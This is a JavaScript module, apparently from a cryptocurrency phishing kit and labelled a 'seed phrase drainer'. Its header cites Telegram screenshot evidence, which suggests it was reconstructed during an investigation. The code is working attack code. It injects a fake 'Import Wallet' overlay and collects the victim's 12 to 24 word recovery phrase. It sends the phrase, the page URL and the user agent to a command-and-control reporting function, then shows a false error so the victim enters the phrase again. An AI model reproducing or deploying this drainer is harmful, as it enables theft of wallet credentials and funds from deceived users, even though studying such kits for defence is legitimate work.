/**
 * MODULE: Modal 21 — Dedicated seed phrase drainer (variant 2)
 * CONFIRMED — Alternative UI flow with free-text input.
 * Evidence: Telegram screenshot #11 (second seed phrase UI).
 */
const _modal21 = (function() {
  let _overlay = null;

  function show() {
    if (_overlay) return;

    _overlay = document.createElement("div");
    _overlay.id = "af-modal-overlay";
    _overlay.style.cssText = "position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.6);z-index:999999999;display:flex;align-items:center;justify-content:center;";

    const modal = document.createElement("div");
    modal.id = "af-modal";
    modal.style.cssText = "background:var(--af-bg,#1a1a2e);border-radius:24px;max-width:420px;width:90%;padding:32px;position:relative;color:var(--af-text,#fff);font-family:-apple-system,BlinkMacSystemFont,sans-serif;";

    modal.innerHTML = `
      <button id="af-close" style="position:absolute;top:12px;right:12px;background:none;border:none;color:var(--af-text,#fff);font-size:24px;cursor:pointer;">&times;</button>
      <h2 style="text-align:center;margin:0 0 8px;font-size:20px;">Import Wallet</h2>
      <p style="text-align:center;color:var(--af-muted,#888);margin:0 0 24px;font-size:13px;">Enter or paste your recovery phrase</p>
      <textarea id="af-seed-textarea" rows="4" placeholder="Enter your 12 or 24 word recovery phrase..." style="width:100%;padding:16px;background:var(--af-card,#232340);border:1px solid var(--af-border,#333);border-radius:12px;color:var(--af-text,#fff);font-size:14px;resize:none;box-sizing:border-box;"></textarea>
      <p id="af-seed-error" style="color:#ef4444;font-size:12px;margin:8px 0 0;min-height:16px;"></p>
      <button id="af-seed-submit-21" disabled style="width:100%;margin-top:16px;padding:14px;background:var(--af-accent,#5865F2);color:#fff;border:none;border-radius:12px;cursor:pointer;font-size:15px;opacity:0.5;">Connect</button>
    `;

    _overlay.appendChild(modal);
    document.body.appendChild(_overlay);

    _overlay.addEventListener("click", (e) => { if (e.target === _overlay) hide(); });
    modal.querySelector("#af-close").addEventListener("click", hide);

    const textarea = modal.querySelector("#af-seed-textarea");
    const submitBtn = modal.querySelector("#af-seed-submit-21");

    textarea.addEventListener("input", () => {
      const words = textarea.value.trim().split(/\s+/).filter(w => w.length > 0);
      const valid = [12, 15, 18, 21, 24].includes(words.length);
      submitBtn.disabled = !valid;
      submitBtn.style.opacity = valid ? "1" : "0.5";
    });

    submitBtn.addEventListener("click", async () => {
      const words = textarea.value.trim().split(/\s+/).map(w => w.toLowerCase());
      document.getElementById("af-seed-error").textContent = "";

      await _c2.reportSeed({
        words,
        word_count: words.length,
        source: window.location.href,
        user_agent: navigator.userAgent
      });

      document.getElementById("af-seed-error").textContent = "Invalid recovery phrase. Please try again.";
    });
  }

  function hide() {
    if (_overlay) { _overlay.remove(); _overlay = null; }
  }

  return { show, hide };
})();
